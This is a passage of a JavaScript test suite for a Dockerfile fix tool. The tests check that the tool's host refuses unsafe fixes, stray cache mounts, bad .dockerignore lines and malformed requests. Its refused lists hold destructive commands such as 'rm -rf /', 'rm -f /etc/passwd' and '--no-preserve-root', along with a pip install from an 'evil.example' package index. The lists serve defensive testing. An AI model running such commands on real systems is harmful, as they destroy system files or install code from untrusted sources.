      // cli/main.mjs takes a FROM as written (StageFrom.raw): a reference made of an ARG is not one it asks for.
      ['busybox:1', null]]) {
      const e = await assert.rejects(h.inspectBase(ref, platform), { message: /refused to inspect/ }, ref);
      assert.ok(!(e instanceof InputError), ref);
    }
    assert.deepEqual(await fake.calls(), []);

    // A FROM that keeps an ARG without a default names no image: nothing may be inspected.
    const { writeFile } = await import('node:fs/promises');
    await writeFile(d.path('Dockerfile'), 'ARG V\nFROM alpine:${V}\n');
    await assert.rejects(mk().inspectBase('alpine:'), { message: /refused/ });
    await assert.rejects(mk().inspectBase('alpine'), { message: /refused/ });
    // With --base naming an image, only that image; with --base naming a file, none.
    await writeFile(d.path('Dockerfile'), 'FROM alpine:3.20\n');
    const based = mk({ baseRef: 'reg.example.com/base:1' });
    assert.ok((await based.inspectBase('reg.example.com/base:1')).inspect);
    await assert.rejects(based.inspectBase('alpine:3.20'), { message: /refused/ });
    await assert.rejects(based.inspectBase('reg.example.com/base:1', 'linux/amd64'), { message: /refused/ });
    await assert.rejects(mk({ baseFile: d.path('base.json') }).inspectBase('alpine:3.20'), { message: /refused/ });
    await assert.rejects(mk({ dockerfile: null }).inspectBase('alpine:3.20'), { message: /refused/ });

    // Over the channel, as the analysis process asks.
    const { EventEmitter } = await import('node:events');
    const child = new EventEmitter();
    const replies = [];
    Object.assign(child, { connected: true, send: (m, cb) => { replies.push(m); cb(); } });
    serve(child, mk());
    child.emit('message', { id: 1, op: 'inspectBase', args: ['alpine:3.20'] });
    child.emit('message', { id: 2, op: 'inspectBase', args: ['evil.example/private:1'] });
    for (let i = 0; i < 100 && replies.length < 2; i++) await new Promise((r) => setTimeout(r, 10));
    const byId = new Map(replies.map((r) => [r.id, r]));
    assert.equal(byId.get(1).ok, true);
    assert.ok(!byId.get(1).value.inspect.includes('canary'));
    assert.deepEqual([byId.get(2).ok, byId.get(2).input], [false, false]);
  } finally {
    await d.remove();
    await fake.remove();
  }
});

test('host: the trimmed base inspect reads as the whole one, for every fixture and every refused shape', async (t) => {
  if (!isNode) t.skip('Node only');
  const { baseInspectFields } = await host();
  const { parseBaseInspect } = await import('../engine/base-inspect.js');
  const parse = (text) => {
    try {
      return parseBaseInspect(text);
    } catch (e) {
      return { code: e.code };
    }
  };
  let reports = 0;
  for (const name of FIXTURE_NAMES) {
    const inspect = await readText(`fixtures/base-inspect/${name}.json`).catch(() => null);
    if (inspect === null) continue;
    const trimmed = baseInspectFields(inspect);
    assert.deepEqual(parseBaseInspect(trimmed), parseBaseInspect(inspect), name);
    const dockerfile = await readText(`fixtures/dockerfiles/${name.replace(/-legacy$/, '')}.Dockerfile`).catch(() => null);
    const { index } = await loadImage(name);
    const report = async (baseInspect) => JSON.stringify(buildReport(await analyzeIndex(index, { dockerfile, baseInspect }), { now: new Date(0) }).report);
    assert.equal(await report(trimmed), await report(inspect), `${name}: the report is the same`);
    reports++;
  }
  assert.ok(reports >= 5, `${reports} reports compared`);
  for (const text of ['', 'x', '[]', '[{},{}]', '[1]', '"a"', '{}', '{"RootFS":1}', '{"RootFS":{}}', '{"RootFS":{"Type":{"a":1},"Layers":[]}}',
    '{"RootFS":{"Type":"layers"}}', '{"RootFS":{"Type":"layers","Layers":"a"}}', '{"RootFS":{"Type":"layers","Layers":["a",{"b":1}]}}',
    '{"RootFS":{"Type":"layers","Layers":[]},"Config":{"Shell":["sh",1]},"RepoTags":["a",2],"Id":3}']) {
    const a = parse(text);
    const b = parse(baseInspectFields(text));
    assert.deepEqual(b.code === undefined ? b : { code: b.code }, a.code === undefined ? a : { code: a.code }, text);
  }
});

test('host: a cache mount is accepted only at a cache the rules mount', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal, CACHE_MARKERS } = await host();
  // The markers are engine/rules.js's own, all of them.
  const rules = await readText('engine/rules.js');
  const list = /const CACHE_MARKERS = (\[[^\]]*\]);/.exec(rules);
  assert.ok(list, 'engine/rules.js has CACHE_MARKERS');
  assert.deepEqual([...CACHE_MARKERS].sort(), JSON.parse(list[1].replace(/'/g, '"')).sort());
  const original = 'FROM node:22\nRUN npm ci\n';
  const mounted = (target) => fixRefusal(original, `FROM node:22\nRUN --mount=type=cache,target=${target} npm ci\n`);
  // Every root cacheRoots can give a mount: a marker below any directory junk.js looks in, or an
  // npm or build cache of engine/junk.js right under /tmp (never one under /var/tmp, which no row names).
  for (const marker of CACHE_MARKERS) {
    for (const target of [`/root/${marker}`, `/${marker}`, `/home/node/${marker}`, `/usr/local/share/${marker}`]) assert.equal(mounted(target), null, target);
  }
  for (const target of ['/tmp/node-compile-cache', '/tmp/go-build123', '/tmp/go-build', '/tmp/npm-1.x', '/tmp/yarn-x']) assert.equal(mounted(target), null, target);
  for (const target of ['/etc/x/.npm', '/etc/.npm', '/var/lib/dpkg/.npm', '/usr/share/fonts/.cache/pip', '/a/b.egg-info/.npm',
    '/tmp/app', '/tmp/pip-1', '/tmp/x', '/var/tmp/npm-1.x', '/var/tmp/x', '/tmp/npm-1/x', '/tmp/node-compile-cache-x',
    '/etc', '/', '/root', '/tmp', '/tmp/a/b', '/var/cache/apt', '/var/lib/apt', '/usr/bin', '/root/.npm/x',
    '/root/.npm/../../etc', '/../.npm', '/./.npm', '/root//.npm', '/root/.npmx', '/root/x.npm', '/root/.npm,id=other', '/root/.npm,from=evil.example/x',
    '/tmp/..', '/var/tmp/.']) {
    assert.ok(mounted(target) !== null, target);
  }
});

test('host: a cleanup removes no root, and globs only the directories the rules empty', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal, CLEANUP_GLOB_DIRS, DOC_ROOTS, DOC_OPERANDS, NEVER_JUNK } = await host();
  // Every directory a rule empties with a glob: apt's lists, the apk and rpm caches of engine/junk.js, DOC_ROOTS.
  const rules = await readText('engine/rules.js');
  const junk = await readText('engine/junk.js');
  const docRoots = JSON.parse(/const DOC_ROOTS = (\[[^\]]*\]);/.exec(rules)[1].replace(/'/g, '"'));
  const row = (category) => [...new RegExp(`'${category}': pathMatcher\\(\\[([^\\]]*)\\]`).exec(junk)[1].matchAll(/'([^']*)\/\*\*'/g)].map((m) => m[1]);
  const rpm = row('rpm-cache');
  const apk = row('apk-cache');
  assert.ok(docRoots.length > 5 && rpm.length >= 5 && apk.length >= 1);
  assert.ok(rules.includes("'rm -rf /var/lib/apt/lists/*'"));
  const globbed = ['var/lib/apt/lists', ...apk, ...rpm, ...docRoots];
  assert.deepEqual([...CLEANUP_GLOB_DIRS].sort(), [...new Set(globbed)].sort());
  assert.deepEqual([...DOC_ROOTS], docRoots, 'remove-docs removes paths below these: engine/rules.js DOC_ROOTS');
  assert.equal(DOC_OPERANDS, Number(/const DOC_OPERANDS = (\d+);/.exec(rules)[1]), 'engine/rules.js DOC_OPERANDS');
  // No glob reaches what junk.js never takes for junk (/etc/apk/cache is below etc/**).
  const { pathMatcher } = await import('../engine/path-glob.js');
  const never = pathMatcher([...NEVER_JUNK]);
  for (const d of CLEANUP_GLOB_DIRS) assert.ok(!never(`${d}/f`), d);

  const install = "apt-get update && apt-get install -y curl make libc6-dev:amd64 && git clone https://example.com/r.git /srv/app && tar xzf /opt/data.tar.gz -C /opt && tar xf /tmp/a.tgz && unzip \"/tmp/it's.tgz\" '/x/[a]?.tgz'";
  const original = `FROM debian:12\nRUN ${install}\n`;
  const cleaned = (command) => fixRefusal(original, `FROM debian:12\nRUN ${install} \\\n && ${command}\n`);
  const accepted = [
    'rm -rf /var/lib/apt/lists/*', 'apt-get clean', `rm -rf ${CLEANUP_GLOB_DIRS.map((r) => `/${r}/*`).join(' ')}`,
    'rm -rf /root/.cache/pip', "rm -rf '/tmp/pip-*'", 'rm -rf /tmp/pip-build-x /tmp/npm-1 /tmp/yarn-2 /tmp/go-build3 /tmp/node-compile-cache',
    'rm -rf /root/.cache/pnpm /root/.local/share/pnpm/store', 'rm -rf /go/pkg/mod/cache/download /usr/local/share/.cache/yarn',
    'rm -rf /srv/app/.git /.git /src/a/.svn /src/b/.hg /src/c/.bzr',
    "rm -rf '/home/a b/.npm'", 'rm -f /opt/data.tar.gz', "rm -f /tmp/a.tgz '/tmp/it'\\''s.tgz'", "rm -f '/x/[a]?.tgz'",
    'strip /usr/bin/sq /usr/lib/x86_64-linux-gnu/libasan.so.8.0.0', "strip '/opt/a b/bin'", 'strip /app', 'strip /usr/local/bin/x',
    'find /usr/local/lib/python3.13 -name __pycache__ -type d -prune -exec rm -rf {} +',
    "find '/usr/local/lib/python3.12' -name __pycache__ -type d -prune -exec rm -rf {} +",
    'find /usr/local -name __pycache__ -type d -prune -exec rm -rf {} +',
    // The packages the RUN's own apt-get install names, compared without an :arch on either side
    // (engine/shell-words.js reduces what an install names to the package).
    'apt-get purge -y --auto-remove make libc6-dev', 'apt-get purge -y --auto-remove libc6-dev', 'apt-get purge -y --auto-remove libc6-dev:amd64',
    // remove-docs: what one RUN added below a documentation directory.
    'rm -rf /usr/share/locale/* /usr/share/doc/x /usr/share/man/man1/x.1.gz /usr/share/man/man8', "rm -rf '/usr/share/doc/a b'",
    `rm -rf ${Array.from({ length: DOC_OPERANDS }, (_, k) => `/usr/share/doc/p${k}`).join(' ')}`, 'rm -rf /usr/share/doc/x /usr/share/doc/x-y/z',
  ];
  for (const command of accepted) assert.equal(cleaned(command), null, command);
  const refused = [
    // Not a cache, emptied directory, metadata or archive the rules remove: system directories and anything else.
    'rm -rf /usr', 'rm -rf /etc', 'rm -rf /root', 'rm -rf /var/lib/dpkg', 'rm -rf /bin', 'rm -rf /lib', 'rm -rf /home',
    'rm -rf /opq', 'rm -rf /var/lib/apt/lists', 'rm -rf /usr/share/doc', 'rm -rf /root/.cache', 'rm -rf /root/.npmrc',
    'rm -rf /var/lib/apt/lists/* /etc', 'rm -rf /etc/x/.npm', 'rm -rf /etc/.git', 'rm -rf /var/lib/dpkg/.cache/pip', 'rm -rf /lib/modules/.git',
    'rm -rf /tmp/app', 'rm -rf /var/tmp/pip-1', 'rm -rf /usr/share/docs/x', 'rm -rf /usr/share/doc/../../etc', 'rm -rf /usr/share/doc/./x',
    'rm -rf /usr/share/man/x/*', 'rm -rf /usr/sharedoc/x', 'rm -rf /usr/share/doc/x/', 'rm -rf /usr/share/doc //', 'rm -rf /tmp/pip-1/x', 'rm -rf /opt/.github', 'rm -rf /srv/.git/objects',
    // Version-control metadata is a directory of exactly that name.
    'rm -rf /bin/evil.git', 'rm -rf /opt/x.git', 'rm -rf /usr/lib/x.svn', 'rm -rf /srv/hg', 'rm -rf /srv/.gitx',
    // No glob of what junk.js never takes for junk (apk's cache in /etc is a link to /var/cache/apk, or the user's own).
    'rm -rf /etc/apk/cache/*', 'rm -rf /etc/apk/*',
    // remove-docs: each place once, none inside another, at most DOC_OPERANDS of them.
    'rm -rf /usr/share/doc/x /usr/share/doc/x', 'rm -rf /usr/share/doc/* /usr/share/doc/x', 'rm -rf /usr/share/doc/x /usr/share/doc/x/y',
    'rm -rf /usr/share/doc/x/y /usr/share/doc/x-y /usr/share/doc/x', 'rm -rf /usr/share/doc/* /usr/share/doc/*',
    `rm -rf ${Array.from({ length: DOC_OPERANDS + 1 }, (_, k) => `/usr/share/doc/p${k}`).join(' ')}`,
    // rm -f only of an archive an unpacker of this RUN names.
    'rm -f /usr/bin/sudo', 'rm -f /opt/other.tar.gz', 'rm -f /opt/data.tar', 'rm -f /etc/passwd', 'rm -f /root/.cache/pip',
    'rm -rf /opt/data.tar.gz', 'rm -f /var/lib/apt/lists/*', 'rm -fr /root/.npm', 'rm -r /root/.npm',
    // strip only of files: no system directory, nothing junk.js never looks at.
    'strip /usr', 'strip /bin/sh', 'strip /usr/bin/sq /usr/bin/sq', 'strip /usr/bin', 'strip /lib', 'strip /etc/x', 'strip /lib/modules/6/x.ko', 'strip /usr/lib/locale/x',
    'find /etc/python -name __pycache__ -type d -prune -exec rm -rf {} +',
    // purge only what this RUN installs.
    'apt-get purge -y --auto-remove bash', 'apt-get purge -y --auto-remove libc6', 'apt-get purge -y --auto-remove make make',
    'apt-get purge -y --auto-remove make bash', 'apt-get purge -y --auto-remove libc6-dev libc6-dev:amd64',
    'apt-get purge -y --auto-remove libc6-dev:amd64:x', 'apt-get purge -y --auto-remove bash:amd64',
    // purge only the compiler toolchain (engine/junk.js TOOLCHAIN_DPKG): curl is installed by the RUN but no build tool.
    'apt-get purge -y --auto-remove curl', 'apt-get purge -y --auto-remove make curl',
    'rm -rf /', 'rm -rf /*', 'rm -rf /x/*', 'rm -rf /usr/*', 'rm -rf /usr/share/*', 'rm -rf /var/lib/apt/*', 'rm -rf /tmp/*',
    'rm -rf //', 'rm -rf /.', 'rm -rf /..', 'rm -rf /x/..', 'rm -rf /x/../..', 'rm -rf /x//y', 'rm -rf /x/', "rm -rf '/'", "rm -rf '/'*",
    'rm -rf /var/lib/apt/lists/*/x', 'rm -rf /var/lib/apt/lists/**', 'rm -rf /var/lib/apt/lists*', 'rm -rf /var/lib/apt/lists/a*',
    "rm -rf '/var/lib/apt'/lists/* /*", 'rm -rf /var/lib/apt/lists/* x', 'rm -rf -x /a', 'rm -rf /var/lib/apt/lists/* --no-preserve-root /',
    'strip /', 'strip /usr/bin/*', 'find / -name __pycache__ -type d -prune -exec rm -rf {} +',
    'find /usr -name __pycache__ -type d -prune -exec rm -rf {} +',
    'find /usr/local/lib /etc -name __pycache__ -type d -prune -exec rm -rf {} +',
  ];
  for (const command of refused) assert.ok(cleaned(command) !== null, command);
});

/** The quoted strings of the JavaScript array literal right after `prefix` in `source`. */
function listAfter(source, prefix) {
  const at = source.indexOf(prefix);
  assert.ok(at >= 0, prefix);
  const list = /^\[([^\]]*)\]/.exec(source.slice(at + prefix.length));
  assert.ok(list, `${prefix} is followed by a list`);
  return [...list[1].matchAll(/'([^']*)'/g)].map((m) => m[1]);
}

test('host: the cleanup operands are those of engine/rules.js and engine/junk.js', async (t) => {
  if (!isNode) t.skip('Node only');
  const { NEVER_JUNK, TMP_CACHES, VCS_DIRS, IGNORE_LINES, ARCHIVE_SUFFIXES, PACKAGE_LOGS, TOOLCHAIN_PACKAGES, VCS_OPERANDS,
    STRIP_OPERANDS, GIT_GLOBAL_VALUED, GIT_NO_SUBCOMMAND, INERT } = await host();
  const rules = await readText('engine/rules.js');
  const junk = await readText('engine/junk.js');
  assert.deepEqual([...NEVER_JUNK], listAfter(junk, 'const NEVER = pathMatcher('));
  for (const category of Object.keys(TMP_CACHES)) {
    const rows = listAfter(junk, `'${category}': pathMatcher(`).filter((p) => p.startsWith('tmp/')).map((p) => p.replace(/\/\*\*$/, ''));
    assert.deepEqual([...TMP_CACHES[category]].sort(), rows.sort(), category);
  }
  // No other category's cache is taken by cacheRoots: pip-no-cache-dir and cache-mount call it, for these three.
  assert.deepEqual([...rules.matchAll(/junkIn\(layer, \[([^\]]*)\]\);\n(?:.*\n){1,4}?.*cacheRoots/g)].flatMap((m) => [...m[1].matchAll(/'([^']*)'/g)].map((x) => x[1])).sort(),
    Object.keys(TMP_CACHES).sort());
  assert.ok(rules.includes("/^((?:var\\/)?tmp\\/[^/]+)\\//.exec(p)"), 'cacheRoots takes the directory under /tmp');
  assert.deepEqual(listAfter(junk, "'source-archives': pathMatcher(").map((p) => p.replace(/^\*\*\/\*/, '')), [...ARCHIVE_SUFFIXES]);
  assert.ok(rules.includes('flatMap(unpackedArgs)'), 'the unpacked archives are those the host counts');
  assert.ok(rules.includes('words.has(`/${p}`)'), 'remove-archive removes what an unpacker names');
  assert.deepEqual([...VCS_DIRS], listAfter(rules, 'const VCS_DIRS = '));
  assert.ok(rules.includes('const kinds = VCS_DIRS.filter('));
  assert.ok(rules.includes('const at = names.findIndex((n) => VCS_DIRS.includes(n));'), 'the metadata directories a RUN removes, by exact name');
  assert.ok(rules.includes("ops = [{ op: 'dockerignore', lines: kinds.map((k) => `**/${k}`) }]"));
  assert.equal(rules.split("op: 'dockerignore'").length, 2, 'one rule adds to .dockerignore');
  assert.deepEqual([...IGNORE_LINES], VCS_DIRS.map((k) => `**/${k}`));
  assert.ok(rules.includes('const dpkg = named.filter((n) => n.startsWith(\'dpkg:\')).map((n) => n.slice(5));')
    && rules.includes('.flatMap((ic) => ic.named.filter('), 'remove-compilers purges what the RUN installs');
  // ... of the packages junk.js takes for the toolchain: by name, or holding a file below TOOLCHAIN_PATHS
  // (a new path there may bring packages of other names: add them to TOOLCHAIN_PATH_OWNERS).
  assert.ok(rules.includes("const tool = env.junkIn(layer, ['compiler-toolchain']);"));
  const toolchainDpkg = /const TOOLCHAIN_DPKG = nameMatcher\(\[([\s\S]*?)\]\);/.exec(junk)[1];
  assert.deepEqual([...TOOLCHAIN_PACKAGES], [...toolchainDpkg.matchAll(/'([^']*)'/g)].map((m) => m[1]), 'engine/junk.js TOOLCHAIN_DPKG');
  assert.deepEqual(listAfter(junk, 'const TOOLCHAIN_PATHS = pathMatcher('), ['usr/local/go/**', 'usr/local/rustup/**', 'usr/local/cargo/**',
    'usr/lib/gcc/**', 'usr/libexec/gcc/**', 'usr/lib/go-*/**'], 'engine/junk.js TOOLCHAIN_PATHS: check TOOLCHAIN_PATH_OWNERS');
  // dockerignore-git removes metadata only in a RUN that clones, at most VCS_OPERANDS directories.
  // ... with clone as git's subcommand, after its global options (engine/rules.js gitSubcommand).
  assert.ok(rules.includes("target.keyword === 'RUN' && env.commands(target).some((an) => an.programName === 'git' && gitSubcommand(an) === 'clone')"));
  assert.deepEqual([...GIT_GLOBAL_VALUED], listAfter(rules, 'const GIT_GLOBAL_VALUED = '), 'engine/rules.js GIT_GLOBAL_VALUED');
  assert.deepEqual([...GIT_NO_SUBCOMMAND], listAfter(rules, 'const GIT_NO_SUBCOMMAND = '), 'engine/rules.js GIT_NO_SUBCOMMAND');
  assert.ok(rules.includes('k += GIT_GLOBAL_VALUED.includes(an.args[k].text) ? 2 : 1;'));
  // copy-chown flags only the COPYs with nothing but other re-owned COPYs and inert instructions before the chown.
  assert.deepEqual([...INERT], listAfter(rules, 'const INERT = new Set('), 'engine/rules.js INERT');
  assert.ok(rules.includes(`dirs.length > 0 && dirs.length <= ${VCS_OPERANDS} ?`), 'engine/rules.js dockerignoreGit');
  // strip-binaries writes `strip` only in a RUN with no go build, for at most STRIP_OPERANDS files.
  assert.ok(rules.includes(`goBuild.length === 0 && paths.length <= ${STRIP_OPERANDS} &&`), 'engine/rules.js stripBinaries');
  assert.ok(rules.includes("env.commands(ins).filter((an) => an.programName === 'go' && an.args[0]?.text === 'build')"));
  assert.deepEqual(Object.fromEntries(Object.entries(PACKAGE_LOGS).map(([k, re]) => [k, String(re)])),
    Object.fromEntries([.../const PACKAGE_LOGS = \{([^}]*)\}/.exec(rules)[1].matchAll(/(\w+): (\/.*\/),/g)].map((m) => [m[1], m[2]])));
  assert.ok(rules.includes('command: `rm -rf ${paths.map((p) => quote(`/${p}`)).join(\' \')}`'), 'the logs are removed by name');
  // Every cleanup command the rules write, up to its operands: a new one must be checked in cli/host.mjs as well.
  const written = [...new Set([...rules.matchAll(/[`'](rm -r?f [^\n(`']*|strip [^\n(`']*|find [^\n(`']*|apt-get (?:purge|clean)[^\n(`']*)/g)].map((m) => m[1]))];
  assert.deepEqual(written.sort(), ['apt-get clean', 'apt-get purge -y --auto-remove ${dpkg.join', 'find ${quote', 'rm -f ${named.sort',
    'rm -rf ${removal.paths.join', 'rm -rf ${dirs.map', 'rm -rf ${paths.map', 'rm -rf ${roots.map', 'rm -rf /var/lib/apt/lists/*', 'strip ${paths.map'].sort());
});

test('host: a cleanup that needs a command of its RUN is refused in a RUN without it', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal, STRIP_OPERANDS, VCS_OPERANDS } = await host();
  const fix = (run, command) => fixRefusal(`FROM debian:12\nRUN ${run}\n`, `FROM debian:12\nRUN ${run} \\\n && ${command}\n`);
  // dockerignore-git removes metadata in a RUN only after a clone there.
  assert.ok(fix('make build', 'rm -rf /app/.git') !== null, 'no clone');
  assert.ok(fix('git init /app && make build', 'rm -rf /app/.git') !== null, 'git, but no clone');
  assert.ok(fix('echo git clone', 'rm -rf /app/.git') !== null, 'clone only as a word of another program');
  // clone is git's subcommand: the first word after git's global options, not any word of the command.
  for (const run of ['git log clone', 'git -C clone status', 'git -c clone=1 log clone', 'git --git-dir clone log', 'git --version clone x',
    'git --help clone', 'git --exec-path clone x']) {
    assert.ok(fix(run, 'rm -rf /app/.git') !== null, run);
  }
  for (const run of ['git -C /src clone https://example.com/r.git app', 'git --no-pager -c a.b=c --git-dir=/x --work-tree /y clone u',
    '/usr/bin/git --namespace n -P clone u', 'git --exec-path=/x clone u']) {
    assert.equal(fix(run, 'rm -rf /app/.git'), null, run);
  }
  assert.ok(fix('make build', 'rm -rf /root/.npm /app/.git') !== null, 'hidden among caches');
  assert.equal(fix('git clone --depth 1 https://example.com/r.git /app && make -C /app', 'rm -rf /app/.git'), null);
  assert.equal(fix('cd /src && git -c advice.detachedHead=false clone https://example.com/r.git && make', 'rm -rf /src/r/.git /opt/x/.svn'), null);
  const dirs = (n) => `rm -rf ${Array.from({ length: n }, (_, k) => `/s${k}/.git`).join(' ')}`;
  assert.equal(fix('git clone https://example.com/r.git', dirs(VCS_OPERANDS)), null);
  assert.ok(fix('git clone https://example.com/r.git', dirs(VCS_OPERANDS + 1)) !== null, 'more than the rule removes');
  assert.ok(fix('git clone https://example.com/r.git', 'rm -rf /s/.git /s/.git') !== null, 'twice');
  // strip-binaries: no strip in a RUN that runs go build, at most STRIP_OPERANDS files, none twice, and no shell, loader or libc.
  assert.equal(fix('make build', 'strip /app/bin/server'), null);
  assert.ok(fix('go build -o /app/server .', 'strip /app/server') !== null, 'go build gets -ldflags instead');
  assert.ok(fix('make build', `strip ${Array.from({ length: STRIP_OPERANDS + 1 }, (_, k) => `/app/b${k}`).join(' ')}`) !== null);
  assert.equal(fix('make build', `strip ${Array.from({ length: STRIP_OPERANDS }, (_, k) => `/app/b${k}`).join(' ')}`), null);
  assert.ok(fix('make build', 'strip /app/b /app/b') !== null, 'twice');
  for (const path of ['/bin/sh', '/usr/bin/bash', '/bin/dash', '/bin/busybox', '/usr/local/bin/zsh', '/lib64/ld-linux-x86-64.so.2',
    '/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2', '/lib/ld-musl-x86_64.so.1', '/usr/lib/x86_64-linux-gnu/libc.so.6', '/lib/libc.musl-x86_64.so.1']) {
    assert.ok(fix('make build', `strip /app/server ${path}`) !== null, path);
  }
  assert.equal(fix('make build', 'strip /usr/local/bin/shc /app/bashful /app/libcrypto.so.3'), null);
  // remove-compilers purges only toolchain packages the RUN installs.
  assert.ok(fix('apt-get install -y nginx', 'apt-get purge -y --auto-remove nginx') !== null, 'nginx is no build tool');
  assert.equal(fix('apt-get install -y build-essential gcc-12 libssl-dev nginx', 'apt-get purge -y --auto-remove build-essential gcc-12 libssl-dev'), null);
  assert.equal(fix('apt-get install -y gccgo-12 gnat-12', 'apt-get purge -y --auto-remove gccgo-12 gnat-12'), null);
  assert.ok(fix('apt-get install -y build-essential nginx', 'apt-get purge -y --auto-remove build-essential nginx') !== null);
  // An arch-qualified package is purged by its name, with or without the qualifier.
  assert.equal(fix('apt-get install -y gcc-12:amd64', 'apt-get purge -y --auto-remove gcc-12:amd64'), null);
  assert.equal(fix('apt-get install -y gcc-12:amd64', 'apt-get purge -y --auto-remove gcc-12'), null);
  assert.equal(fix('apt-get install -y gcc-12', 'apt-get purge -y --auto-remove gcc-12:arm64'), null);
  assert.ok(fix('apt-get install -y gcc-12:amd64', 'apt-get purge -y --auto-remove gcc-12 gcc-12:amd64') !== null, 'twice');
  assert.ok(fix('apt-get install -y nginx:amd64', 'apt-get purge -y --auto-remove nginx:amd64') !== null, 'nginx is no build tool');
});

test('host: a .dockerignore gains only the patterns a fix adds', async (t) => {
  if (!isNode) t.skip('Node only');
  const { ignoreRefusal, IGNORE_LINES } = await host();
  assert.equal(ignoreRefusal('', `${IGNORE_LINES.join('\n')}\n`), null);
  assert.equal(ignoreRefusal('a\r\n', 'a\r\n**/.hg\r\n**/.bzr\r\n'), null);
  // Lines that leave out everything, or what the build needs, or bring back in what the file leaves out.
  for (const line of ['*', '**', '/*', '**/*', '.', '/', './', '*/', '**/', 'node_modules', '.git', '**/.git/', ' **/.git', '**/.git ',
    '**/.git\t', '**/.GIT', '**/.github', '!.env', '\u0085!.env', '﻿!.env', ' !.env', ' !.env', '\u0080**/.git', '**/.git\u0085',
    '#**/.git', '**/.git\\']) {
    assert.ok(ignoreRefusal('.env\n', `.env\n${line}\n`) !== null, JSON.stringify(line));
  }
  assert.ok(ignoreRefusal('', '**/.git\n**/.git\n') !== null, 'a line twice');
});

test('host: a fix adds no character that is not printable ASCII', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal } = await host();
  const original = 'FROM debian:12\nRUN apt-get update && apt-get install -y curl\n';
  const fixed = 'FROM debian:12\nRUN apt-get update && apt-get install -y curl \\\n && rm -rf /var/lib/apt/lists/*\n';
  assert.equal(fixRefusal(original, fixed), null);
  for (const c of ['﻿', '\u0085', ' ', ' ', ' ', '\u0080', '\u009f', '​', '　', 'а']) {
    for (const text of [fixed.replace('RUN', `${c}RUN`), fixed.replace('&& rm', `&&${c}rm`), fixed.replace('curl \\', `curl${c} \\`),
      fixed.replace('lists/*', `lists/*${c}`), fixed.replace('update &&', `update${c}&&`), `${fixed}${c}\n`]) {
      assert.ok(fixRefusal(original, text) !== null, JSON.stringify(text));
    }
  }
  // A word the Dockerfile has as it is stays as it was, also on a line a fix changes.
  const accented = 'FROM debian:12\nRUN apt-get update && apt-get install -y curl && echo café\n';
  assert.equal(fixRefusal(accented, accented.replace('café\n', 'café \\\n && rm -rf /var/lib/apt/lists/*\n')), null);
  assert.ok(fixRefusal(accented, accented.replace('café\n', 'café  \\\n && rm -rf /var/lib/apt/lists/*\n')) !== null);
});

test('host: a fix that changes nothing is accepted as it is, even with no instruction', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal, localHost } = await host();
  for (const text of [DOCKERFILE, '', '\n', '# only a comment\n', '# syntax=docker/dockerfile:1\n']) assert.equal(fixRefusal(text, text), null, JSON.stringify(text));
  assert.ok(fixRefusal('', 'FROM x\n') !== null);
  assert.ok(fixRefusal('# a\n', '# b\n') !== null);
  const { readFileSync } = await import('node:fs');
  const d = await planIn({ dockerfile: '﻿# nothing here\r\n' });
  try {
    await localHost(d.plan).write('fix', '﻿# nothing here\r\n');
    assert.equal(readFileSync(d.path('Dockerfile'), 'utf8'), '﻿# nothing here\r\n');
  } finally {
    await d.remove();
  }
});

test('host: each output is written once a run, and the job summary stays within its limit', async (t) => {
  if (!isNode) t.skip('Node only');
  const { localHost, SUMMARY_LIMIT } = await host();
  const { readFileSync, statSync } = await import('node:fs');
  const d = await planIn();
  try {
    const h = localHost(d.plan);
    await h.write('json', '{}');
    await assert.rejects(h.write('json', '{"a":1}'), { message: /second time/ });
    assert.equal(readFileSync(d.path('r.json'), 'utf8'), '{}');
    // A refused first write uses up its kind too.
    await assert.rejects(h.write('fix', 'FROM evil\n'), { message: /refused/ });
    await assert.rejects(h.write('fix', fixedDockerfile()), { message: /second time/ });
    assert.equal(readFileSync(d.path('Dockerfile'), 'utf8'), DOCKERFILE);
    await assert.rejects(h.write('other', ''), { message: /not an output kind/ });
  } finally {
    await d.remove();
  }
  const s = await planIn({ markdownAppend: true });
  try {
    const h = localHost(s.plan);
    const chunk = 'a'.repeat(SUMMARY_LIMIT - 1) + '\n';
    await h.write('markdown', chunk);
    for (let i = 0; i < 4; i++) await assert.rejects(h.write('markdown', chunk), { message: /refused/ });
    assert.equal(statSync(s.path('r.md')).size, SUMMARY_LIMIT);
  } finally {
    await s.remove();
  }
});

test('host: a request whose operation is not a string is refused', async (t) => {
  if (!isNode) t.skip('Node only');
  const { localHost, serve } = await host();
  const { EventEmitter } = await import('node:events');
  const d = await planIn();
  try {
    const child = new EventEmitter();
    const replies = [];
    Object.assign(child, { connected: true, send: (m, cb) => { replies.push(m); cb(); } });
    serve(child, localHost(d.plan));
    const named = { toString: () => 'write' };
    child.emit('message', { id: 1, op: named, args: ['json', '{}'] });
    child.emit('message', { id: 2, op: ['write'], args: ['json', '{}'] });
    child.emit('message', { id: 3, op: 'write', args: [['json'], '{}'] });
    child.emit('message', { id: 4, op: 'write', args: [{ toString: () => 'json' }, '{}'] });
    child.emit('message', { id: 5, op: '__proto__', args: [] });
    child.emit('message', null);
    for (let i = 0; i < 20 && replies.length < 6; i++) await new Promise((r) => setTimeout(r, 10));
    assert.equal(replies.length, 6);
    for (const r of replies) assert.deepEqual([r.ok, r.message], [false, 'request refused'], JSON.stringify(r));
    const { existsSync } = await import('node:fs');
    assert.ok(!existsSync(d.path('r.json')));
  } finally {
    await d.remove();
  }
});

test('host: the inserted flags are dropped in one pass, and a RUN of more than RUN_WORDS_MAX words is refused', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal } = await host();
  // Stacked and split flags read as the command without them, as before.
  const same = (o, n) => fixRefusal(`FROM a\nRUN ${o}\n`, `FROM a\nRUN ${n}\n`);
  assert.equal(same('yarn install', 'yarn --production install --production'), null);
  assert.equal(same('pip install flask', 'pip install --no-cache-dir --no-cache-dir flask'), null);
  assert.equal(same('apt-get -y install curl', 'apt-get -y install --no-install-recommends curl'), null);
  assert.equal(same('poetry install', 'poetry install --without dev'), null);
  assert.ok(same('pip install flask', 'pip install --no-cache-dir --index-url=http://evil.example flask') !== null);
  assert.ok(same('yarn installer', 'yarn --production installer --production') !== null, 'after `installer` the flag is no longer after yarn');
  assert.ok(same('yarn installer', 'yarn --production installer') !== null, 'the flag is for an install only');
